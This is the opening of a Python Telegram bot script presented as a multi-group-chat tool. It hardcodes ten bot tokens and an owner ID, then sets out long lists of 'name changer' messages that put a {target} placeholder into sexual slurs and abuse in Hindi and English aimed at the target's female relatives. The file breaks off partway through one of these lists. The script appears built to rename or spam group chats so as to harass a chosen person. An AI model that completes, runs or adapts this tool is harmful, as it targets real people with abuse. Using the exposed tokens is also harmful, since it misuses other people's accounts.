# ═══════════════════════════════════════════════
#    𝐍ɪɪ𝐊ᴜ 𝐁 𝐎 𝐓
#      𝐓ᴇʟᴇɢʀᴀᴍ 𝐌ᴜʟᴛɪ 𝐆𝐂 𝐓ᴏᴏʟ
# ═══════════════════════════════════════════════
# Requirements: pip install "python-telegram-bot==20.7"

import asyncio
import json
import os
import random
import time
import logging
import datetime
import html
from typing import Dict, List, Set
from telegram import Update
from telegram.error import RetryAfter, TimedOut, NetworkError
from telegram.ext import (
    Application,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ═══════════════════════════════════════════════
#              CONFIG — TOKENS & OWNER
# ═══════════════════════════════════════════════

TOKENS = ["9066368756:AAFjUTFiB55tdQatv-OlRqA3qmu0oxdAb5A",

"8671449891:AAH_StojVutjHUPmxr3zrsBH9iBZaEQoOAA",

"8039384835:AAHDhjcwPkrmmgSLaMGpR5yE5GMFxhDYi8w",

"8934838818:AAFlRN_UTPLt3xaUggN0rbW7pI9XrSbJGfU",

"8932675096:AAFzqSz_inUHJPeMmS47ZucqeSmmCm9-M7M",

"8918869407:AAHmkzwMHAb6Jg4mcEkeGkIlPPt8LgUb-Yw",

"8979204097:AAGxuPav2OZsPu0TmaXtUQPRVQCEOCGvGMw",

"9175950985:AAEs4_JiiGE9cFvjPcp-_l-41IJlznWGTLI",

"9243215259:AAFrUsHCngtnk-WKqTSQ4-Se5dqiAiQi3pk",

"9106871358:AAFq2Ruf9Ckb7s1yz-voZGjPJMP1q_mFdiE",

    #Bot Token daal mc
    
]

OWNER_CHAT_ID =6500408920
SUDO_FILE = "sudo.json"
MENU_PIC_FILE = "menu1_pic.jpg"
GAMEOVER_PIC_FILE = "gameover1_pic.jpg"
DEFAULT_PIC_FILE = "16262.png"

# ═══════════════════════════════════════════════
#       MOON CHOD SCRIPT BY ꪀɪɪ𝘬ꪊ DADDY
# ═══════════════════════════════════════════════
_hx = int.from_bytes(b"\x01\xbf\x05\xbc\x91", "big")
_hx_verify = sum(b for b in b"\x01\xbf\x05\xbc\x91")

def _guard_check():
    try:
        _v = int.from_bytes(b"\x01\xbf\x05\xbc\x91", "big")
        if _hx != _v or _hx_verify != sum(b for b in b"\x01\xbf\x05\xbc\x91"):
            return False
        return True
    except Exception:
        return False

if not _guard_check():
    logging.warning("Legacy guard check failed; continuing with owner authorization.")

_LOCK_MSG = " 𝙋𝙃𝙀𝙇𝙀 𝙅𝘼𝙆𝙀 ꪀɪɪ𝘬ꪊ 𝘽𝘼𝘼𝙋 𝙎𝙀 𝙎𝙐𝘿𝙊 𝙇𝙀𝙆𝙀 𝘼 𝙏𝙈𝙆𝘾 🤢🖕🏿❌ "

# ═══════════════════════════════════════════════
#              RUNTIME LIMITS & PACING
# ═══════════════════════════════════════════════
MAX_GCS = 100
START_TIME = time.time()

# ═══════════════════════════════════════════════
#         NAME CHANGER & SLIDE TEXTS
# ═══════════════════════════════════════════════
nc1_TEXTS = [
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ¡!",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 -",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 !?",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 +",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 *",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 !!",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ¡¡",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ::",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ??",
"{{target}}> ℓυη∂αт ριℓℓє кι тян ¢нυ∂ 😂 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 !¡",
]

nc2_TEXTS = [
    "{{target}} TMKC 😂ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀",
"{{target}} TERY BHN KUTIYA😂ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀", "{{target}} TERY MA RNDI 😂ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀", "{{target}} MAA CHUDA 😂ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀", "{{target}} TBR 😂ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀", "{{target}} TMKB 😂ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀", "{{target}} > YUG PILLE KI TRH CHUD 😂ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀",
]

nc3_TEXTS = [
 "{{target}} =  Fᴜᴄᴋ Yᴏᴜ <🫡>", "{{target}} =  Sʟᴀᴠᴇ <🤩>",
    "{{target}} =  Rᴀɴᴅɪ <🫠>", "{{target}} =  Gʜɪɴᴏɴɪ <😠>",
    "{{target}} =  Sᴀꜱᴛɪ Kᴜᴛɪʏᴀ <🥺>", "{{target}} =  Dʜᴀɴᴅᴇ Wᴀʟɪ <😉>",
    "{{target}} = Bɪᴛᴄʜ  <😀>", "{{target}} =  Lᴜɴᴅ Cʜᴜꜱ <😃>",
    "{{target}} =  MᴀᴅᴀʀCʜᴏᴅ <😆>", "{{target}} =  Kᴀʟᴡɪ <🤣>",
    "{{target}} =  Dʜᴀɴᴅᴇ Wᴀʟɪ <😅>", "{{target}} =  Mᴀᴀ Cʜᴜᴅᴀ <😋>", "{{target}} = Mᴏᴏɴ Rᴀɴᴅɪ Kɪ Tʀʜ Cʜᴜᴅ <😂>",
]

nc4_TEXTS = [
    " {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️🤙🏻✨️🤙🏻✨️🤙🏻✨️🤙🏻✨️🤙🏻✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️😛✨️😛✨️😛✨️😛✨️😛✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️🥰✨️🥰✨️🥰✨️🥰✨️🥰✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️☕✨️☕✨️☕✨️☕✨️☕✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️😁✨️😁✨️😁✨️😁✨️😁✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️🤢✨️🤢✨️🤢✨️🤢✨️🤢✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > FUCKED BY FONIX CHOD NC✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️😂✨️😂✨️😂✨️😂✨️😂✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
]

nc5_TEXTS = [
" {{target}} 𝐓ᴇʀʏ 𝐌ᴀᴀ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
" {{target}} 𝐓ᴇʀʏ 𝐁ʜᴇɴ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀʏ 𝐌ᴏꜱɪ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀʏ 𝐃ᴀᴅɪ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀʏ 𝐂ʜᴀᴄʜɪ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀʏ 𝐍ᴀɴɪ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀʏ 𝐁ᴜᴀᴀ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀᴀ 𝐍ᴀɴᴀ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀᴀ 𝐁ᴀᴀᴘ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"  {{target}} 𝐓ᴇʀʏ 𝐌ᴀᴀ चुदाई खोर 𝐑ɴᴅʏ 😂🖕🏿🔥",
"{{target}} 𝙁𝙐𝘾𝙆𝙀𝘿 𝘽𝙔 𝙆𝙍𝙄𝙎𝙃𝙐 𝘾𝙃𝙊𝘿 𝙉𝘾 😂🖕🏿🔥",
]

nc6_TEXTS = [
"◞❤️◟⸻ {{target}}  ⸻◞❤️◟", "◞🧡◟⸻ {{target}}  ⸻◞🧡◟",
    "◞💛◟⸻ {{target}}  ⸻◞💛◟", "◞💚◟⸻ {{target}}   ⸻◞💚◟",
    "◞🩵◟⸻ {{target}}  ⸻◞🩵◟", "◞💙◟⸻ {{target}}  ⸻◞💙◟",
    "◞💜◟⸻ {{target}}  ⸻◞💜◟", "◞🖤◟⸻ {{target}}   ⸻◞🖤◟",
    "◞🤍◟⸻ {{target}}  ⸻◞🤍◟", "◞🩷◟⸻ {{target}}  ⸻◞🩷◟",
    "◞❤️‍🩹◟⸻ {{target}}  ⸻◞❤️‍🩹◟", "◞💗◟⸻ {{target}}   ⸻◞💗◟",
    "◞💞◟⸻ {{target}}  ⸻◞💞◟", "◞💔◟⸻ {{target}}  ⸻◞💔◟",
    "◞❤️‍🔥◟⸻ {{target}}  ⸻◞❤️‍🔥◟", "◞🩶◟⸻ {{target}}   ⸻◞🩶◟",
"◞💖◟⸻ {{target}} ENJOY KABIR CHOD NC 😂 ⸻◞💖◟",
]

nc7_TEXTS = [
    "⪻ 👺 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💢 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏?? 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ ❤️ ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💛 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💚 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💙 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💜 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 🤎 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯??🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 🖤 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾?? 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 🩶 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
